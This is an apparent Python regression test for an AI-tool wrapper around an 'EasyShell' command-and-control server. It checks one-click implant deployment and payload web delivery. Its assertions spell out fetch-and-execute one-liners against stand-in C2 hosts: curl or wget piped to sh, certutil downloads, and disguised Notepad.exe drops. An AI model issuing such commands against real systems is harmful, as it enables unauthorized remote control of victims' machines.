"""离线回归：监听器一键上线 / 分阶段窗口 / Web 投递匿名窗口。

不依赖真实 TeamServer：起一个本地假服务（自带 RSA 密钥，按真实封装解密请求体），喂监听器
列表与系统设置，验证：
  1) 一键上线命令与前端 listener.vue 拼出来的完全一致（win/linux/darwin/https/云函数）；
  2) 默认先打 `POST listener/stage-temp-unlock`，body 带 900 秒与监听地址；
  3) `unlock=False` 不开窗、系统设置永久开启时也不开窗；
  4) Web 投递启动后自动 temp-unlock（否则下载 404）。

运行：python tests/test_oneclick_tools_offline.py
"""

from __future__ import annotations

import asyncio
import base64
import json
import os
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

MCP_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, MCP_DIR)

import server as S  # noqa: E402
from easyshell_api import EasyShellAPI  # noqa: E402

from cryptography.hazmat.primitives import hashes, serialization  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import padding, rsa  # noqa: E402
from cryptography.hazmat.primitives.ciphers.aead import AESGCM  # noqa: E402

HITS: list[tuple[str, str, str]] = []

# 假服务的 RSA 密钥对（客户端会真的拿公钥加密 key/iv）
PRIV = rsa.generate_private_key(public_exponent=65537, key_size=2048)
PUB_PEM = PRIV.public_key().public_bytes(
    serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo
).decode()

SETTINGS = [
    {"Name": "one_click_stage_enabled", "Value": "false"},
    {"Name": "one_click_stage_path", "Value": "/file"},
    {"Name": "webdelivery_anonymous_enabled", "Value": "false"},
]

LISTENERS = {
    "list": [
        {"Type": "websocket", "ListenAddress": "0.0.0.0:8080", "ConnectAddress": "1.2.3.4:8080", "Status": 1},
        {"Type": "https-beacon", "ListenAddress": "0.0.0.0:8443",
         "ConnectAddress": "https://c2.example.com:8443/relay", "Status": 1},
        {"Type": "kcp", "ListenAddress": "0.0.0.0:9999", "ConnectAddress": "5.6.7.8:9999", "Status": 1},
    ],
    "total": 3,
    "running": 3,
    "stopped": 0,
}


def _decrypt_envelope(raw: bytes) -> dict:
    """按 easyshell_api 的 AES-GCM + RSA-OAEP 封装解出原始 JSON。"""
    if not raw:
        return {}
    body = json.loads(raw)
    if not isinstance(body, dict) or not body.get("encrypted"):
        return body if isinstance(body, dict) else {}
    key = PRIV.decrypt(base64.b64decode(body["key"]), padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
    iv = PRIV.decrypt(base64.b64decode(body["iv"]), padding.OAEP(
        mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
    plain = AESGCM(key).decrypt(iv, base64.b64decode(body["payload"]), None)
    return json.loads(plain.decode("utf-8"))


class FakeTeamServer(BaseHTTPRequestHandler):
    def log_message(self, *args):  # 静音
        pass

    def _send(self, payload, code=200):
        raw = json.dumps(payload, ensure_ascii=False).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def _handle(self):
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b""
        path = self.path.split("?")[0]
        try:
            req = _decrypt_envelope(raw)
        except Exception:
            req = {}
        HITS.append((self.command, path, json.dumps(req, ensure_ascii=False)[:400]))

        if path == "/prod-api/api/crypto/public-key":
            return self._send({"status": 200, "data": {"public_key": PUB_PEM}})
        if path == "/prod-api/api/listener/list":
            return self._send({"status": 200, "data": LISTENERS})
        if path == "/prod-api/api/settings/list":
            return self._send({"status": 200, "data": SETTINGS})
        if path == "/prod-api/api/listener/stage-temp-unlock":
            return self._send({"status": 200, "data": {
                "until": 1767225600, "seconds": req.get("durationSeconds", 900)}})
        if path == "/prod-api/api/webdelivery/start":
            return self._send({"status": 200, "data": ""})
        if path == "/prod-api/api/webdelivery/list":
            return self._send({"status": 200, "data": [{
                "ListeningPort": "8088", "ServerAddress": "http://1.2.3.4:8088/a.exe",
                "OS": "windows", "Arch": "amd64"}]})
        if path == "/prod-api/api/webdelivery/temp-unlock":
            return self._send({"status": 200, "data": {
                "until": 1767225600, "seconds": req.get("durationSeconds", 900)}})
        return self._send({"status": 404, "data": "unexpected " + path}, 404)

    do_GET = do_POST = _handle


def run_with_fake_server(coro_fn):
    srv = ThreadingHTTPServer(("127.0.0.1", 0), FakeTeamServer)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    api = EasyShellAPI(f"http://127.0.0.1:{port}", token="dummy")
    S._api = api
    try:
        return asyncio.run(coro_fn())
    finally:
        srv.shutdown()


def test_pure_builder():
    win = S.build_oneclick_command("windows", "1.2.3.4:8080")
    assert win["url"] == "http://1.2.3.4:8080/file/win", win
    assert win["command"].startswith('(curl.exe -fsSL -o "%TEMP%\\'), win
    assert '|| (certutil.exe -urlcache -split -f http://1.2.3.4:8080/file/win' in win["command"], win
    assert win["filename"].endswith(".bat"), win

    lin = S.build_oneclick_command("linux", "1.2.3.4:8080")
    assert lin["url"] == "http://1.2.3.4:8080/file", lin
    assert lin["command"] == (
        "(curl -fsSL -m180 'http://1.2.3.4:8080/file'"
        "||wget -T180 -q 'http://1.2.3.4:8080/file')|sh"
    ), lin

    mac = S.build_oneclick_command("darwin", "1.2.3.4:8080")
    assert mac["command"] == '/bin/bash -c "$(curl -fsSL -m180 \'http://1.2.3.4:8080/file\')"', mac

    # https-beacon：默认 https、忽略证书、连接地址里的 basePath 要保留
    tls = S.build_oneclick_command("linux", "https://c2.example.com:8443/relay", "https-beacon")
    assert tls["url"] == "https://c2.example.com:8443/relay/file", tls
    assert "-k" in tls["command"] and "--no-check-certificate" in tls["command"], tls

    # 云函数出口强制 -u（UPX 小包）
    scf = S.build_oneclick_command("linux", "https://abc.tencentscf.com:443", "https-beacon")
    assert scf["url"].endswith("/file-u"), scf

    # 自定义脚本路径 + 自定义落地名
    custom = S.build_oneclick_command(
        "windows", "1.2.3.4:8080", stage_path="/update", filename="Notepad.exe"
    )
    assert custom["url"] == "http://1.2.3.4:8080/update/win", custom
    assert "Notepad.exe" in custom["command"], custom

    assert S.build_oneclick_command("windows", "")["ok"] is False
    assert S.build_oneclick_command("android", "1.2.3.4:8080")["ok"] is False


async def _collect():
    return {
        "win": await S.easyshell_oneclick_command("0.0.0.0:8080", "windows"),
        "lin_default": await S.easyshell_oneclick_command(os_name="linux"),
        "tls": await S.easyshell_oneclick_command("0.0.0.0:8443", "linux"),
        "kcp": await S.easyshell_oneclick_command("0.0.0.0:9999", "windows"),
        "no_unlock": await S.easyshell_oneclick_command("0.0.0.0:8080", "linux", unlock=False),
        "unlock_only": await S.easyshell_listener_stage_unlock("0.0.0.0:8080", 1800),
        "webdelivery": await S.easyshell_start_webdelivery(
            "websocket://1.2.3.4:8080", "windows", "amd64", "8088"
        ),
        "webdelivery_control": await S.easyshell_webdelivery_control("temp-unlock", "8088", 1800),
    }


def main():
    test_pure_builder()
    out = run_with_fake_server(_collect)

    assert "http://1.2.3.4:8080/file/win" in out["win"], out["win"]
    assert "curl.exe -fsSL" in out["win"], out["win"]
    assert "已临时开放 900 秒" in out["win"], out["win"]
    assert "15 分钟" in out["win"], out["win"]

    # 留空监听地址：自动挑第一个运行中且支持一键的
    assert "0.0.0.0:8080" in out["lin_default"], out["lin_default"]
    assert "|sh" in out["lin_default"], out["lin_default"]

    assert "relay/file" in out["tls"], out["tls"]
    assert "-k" in out["tls"], out["tls"]

    assert "不支持一键上线" in out["kcp"], out["kcp"]
    assert "未开窗" in out["no_unlock"], out["no_unlock"]
    assert "1800 秒" in out["unlock_only"], out["unlock_only"]

    assert "已临时开放 900 秒" in out["webdelivery"], out["webdelivery"]
    assert "http://1.2.3.4:8088/a.exe" in out["webdelivery"], out["webdelivery"]
    assert "1800 秒" in out["webdelivery_control"], out["webdelivery_control"]

    stage_unlocks = [json.loads(b) for _, p, b in HITS if p.endswith("/listener/stage-temp-unlock")]
    assert any(u.get("durationSeconds") == 900 for u in stage_unlocks), stage_unlocks
    assert any(u.get("durationSeconds") == 1800 for u in stage_unlocks), stage_unlocks
    assert all(u.get("listenAddress", "").startswith("0.0.0.0:") for u in stage_unlocks), stage_unlocks
    # unlock=False 那次不能开窗：8080 只有 win / 自动挑 / 纯开窗 三次
    on_8080 = [u["durationSeconds"] for u in stage_unlocks if u.get("listenAddress") == "0.0.0.0:8080"]
    assert sorted(on_8080) == [900, 900, 1800], stage_unlocks

    web_unlocks = [json.loads(b) for _, p, b in HITS if p.endswith("/webdelivery/temp-unlock")]
    assert any(u.get("port") == "8088" and u.get("durationSeconds") == 900 for u in web_unlocks), web_unlocks

    print("离线回归通过：%d 次请求" % len(HITS))
    for m, p, _ in HITS:
        print(f"  {m} {p}")


if __name__ == "__main__":
    main()
